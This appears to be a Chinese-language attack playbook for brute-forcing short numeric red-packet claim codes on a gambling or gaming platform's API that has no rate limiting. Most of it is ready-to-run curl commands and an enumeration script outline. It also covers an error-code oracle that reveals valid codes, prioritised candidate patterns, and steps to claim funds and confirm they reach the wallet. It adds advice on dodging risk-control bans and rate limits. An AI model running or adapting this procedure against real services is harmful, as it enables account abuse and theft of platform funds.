# 口令红包 claim-command 弱凭据在线枚举（短纯数字 + 零频控）

## 适用面 / 前置条件

- 目标为自研博彩/游戏平台，红包活动接口族 `/api/red-packets/*`（Express 网关 + nginx）。
- 一个可自注册的普通账号：`POST /api/auth/register` → `POST /api/auth/login` 拿 HS256 `Bearer` JWT（无需实名、无需充值）。
- `deviceFingerprint` 任意 64 位小写 hex（客户端自算 SHA-256，服务端不校验来源）。
- **必须 `curl --noproxy '*'` 直连**：走本机代理会改变出口 IP/改写响应，导致 429 或 `code=000` 假象。
- 限速自律：≤10 req/s、4 线程以内，避免把「无限速」打成 DoS。

## 0) 先建三态基线（必做，否则会把网关兜底当业务码）

```bash
API=https://<api-host>; T='<自有账号JWT>'; J='Content-Type: application/json'; FP='<64位小写hex>'

# 阴性：不存在的口令 → 404 INVALID_COMMAND（75B）
curl -s --noproxy '*' -w '\n[%{http_code} %{size_download}B]\n' \
  -X POST "$API/api/red-packets/claim-command" \
  -H "Authorization: Bearer $T" -H "$J" \
  -d "{\"commandCode\":\"ZZZZ9999\",\"deviceFingerprint\":\"$FP\"}"

# 阳性对照：历史真实口令 123456（已领完）→ 400 RED_PACKET_EXHAUSTED（75B）
curl -s --noproxy '*' -w '\n[%{http_code} %{size_download}B]\n' \
  -X POST "$API/api/red-packets/claim-command" \
  -H "Authorization: Bearer $T" -H "$J" \
  -d "{\"commandCode\":\"123456\",\"deviceFingerprint\":\"$FP\"}"
```

期望：
- 不存在：`HTTP 404 / 75B` `{"success":false,"error":{"code":"INVALID_COMMAND","message":"口令无效或红包不存在"}}`
- 存在已领完：`HTTP 400 / 75B` `{"success":false,"error":{"code":"RED_PACKET_EXHAUSTED","message":"红包已领完"}}`

## 1) 零频控 / 零失败锁定验证（单连接 20 发）

```bash
# 同一 keep-alive 连接连发 20 次（python3 http.client 或 curl 复用连接）
for i in $(seq -w 0 19); do
  curl -s --noproxy '*' -o /dev/null -w '%{http_code} %{time_total}\n' \
    -X POST "$API/api/red-packets/claim-command" \
    -H "Authorization: Bearer $T" -H "$J" \
    -d "{\"commandCode\":\"1000$i\",\"deviceFingerprint\":\"$FP\"}"
done
```

判据：20 次全部快速返回、**429=0、无延迟递增**。本次实测合计 4.65s（avg 0.232s / min 0.196 / max 0.887），属「单连接约 4.3 req/s、无任何限速」。

## 2) 批量枚举（4 线程，逐发落盘）

候选集（按真实口令形态收敛，先小后大）：
- 重复数字族：`0000/1111/.../9999`
- 顺子/回文：`1234/4321/1212/2121`
- 吉祥数：`1688/1314/520/521/666/888/886/688/168/158/188/518/918/999`
- 年份：`2023~2026`；组合：`0101/1122`；长叠字：`66668888`
- 全量：4 位 `0000~1999`（本轮实际跑的规模 2037 个）

```python
# sweep.py 核心：4 线程、每发 0.15~0.28s 抖动、逐行写 res.jsonl
# {"code":"<候选>","http":404,"body_code":"INVALID_COMMAND"}
```

判据（四态 oracle，稳定可分）：
| 响应 | 含义 |
|---|---|
| `404 INVALID_COMMAND` | 口令不存在 |
| `400 RED_PACKET_EXHAUSTED` | **口令真实存在**、已领完 |
| `400 RED_PACKET_EXPIRED` | 口令真实存在、已过期 |
| `400 CLAIM_FAILED` | 输入形态异常（长度/字符集） |

本轮回显：`Counter{(404,'INVALID_COMMAND'):2036, (400,'RED_PACKET_EXHAUSTED'):1}`，唯一命中 `66668888` → `400/85B RED_PACKET_EXHAUSTED`；总耗时 210s（≈9.7 req/s），`stats={'req':2037,'429':0,'5xx':0,'err':0}`。

口径换算：~10 req/s 下 4 位数字空间约 17 分钟、6 位约 28 小时；真实口令已观察到的形态全部是短纯数字叠字/顺子（`123456 / 666666 / 888888 / 88888 / 88888888 / 66668888`），优先打这几类模式族。

## 3) 入金闭环验证（命中 live 口令才做）

```bash
# 命中后立即领取（同一账号）
curl -s --noproxy '*' -X POST "$API/api/red-packets/claim-command" \
  -H "Authorization: Bearer $T" -H "$J" \
  -d "{\"commandCode\":\"<live码>\",\"deviceFingerprint\":\"$FP\"}"

# 三处闭环（缺一不可）
curl -s --noproxy '*' -H "Authorization: Bearer $T" "$API/api/red-packets/my-claims"
curl -s --noproxy '*' -H "Authorization: Bearer $T" "$API/api/me"
curl -s --noproxy '*' -H "Authorization: Bearer $T" "$API/api/wallet/ledger?limit=20"
```

- 成立：`my-claims` 出现该红包记录 + `/api/me` 的 `balanceCents` 增加 + `ledger` 新增一笔入账流水。
- 不成立：三者任一不变即未变现（此时只能定「弱凭据可枚举面」，不要报成已入金）。
- 本轮实测：`my-claims {"claims":[]}`、`balanceCents="0"/version=0`、`ledger {"items":[],"total":0}` → 零入账，故 medium。

## 常见失败原因

1. **401/403 或 `UNAUTHORIZED`**：JWT 过期/账号被风控；重新注册并只做低频枚举。
2. **429 或连接被重置**：目标若已加频控；降为单线程 + 1.5~2s 抖动，先重跑单连接 benchmark 确认。
3. **404 返回 HTML / 504**：vhost 或代理问题；确认打的是 API 域而不是 SPA 域，并加 `--noproxy '*'`。
4. **全部 INVALID_COMMAND**：候选集形态不对（真实码是短纯数字，不含字母/语义词），或红包活动已全部结算；先跑 `123456/666666/888888` 确认 oracle 仍有效。
5. **只判 HTTP 状态码**：该端点 400/404 都是业务错误体，务必判 `error.code`；`200 + success:true` 才是领取成功。
6. **把「已领完」当失败**：`RED_PACKET_EXHAUSTED` 是**口令存在**的强证据，应记入真实口令集合用于模式收敛。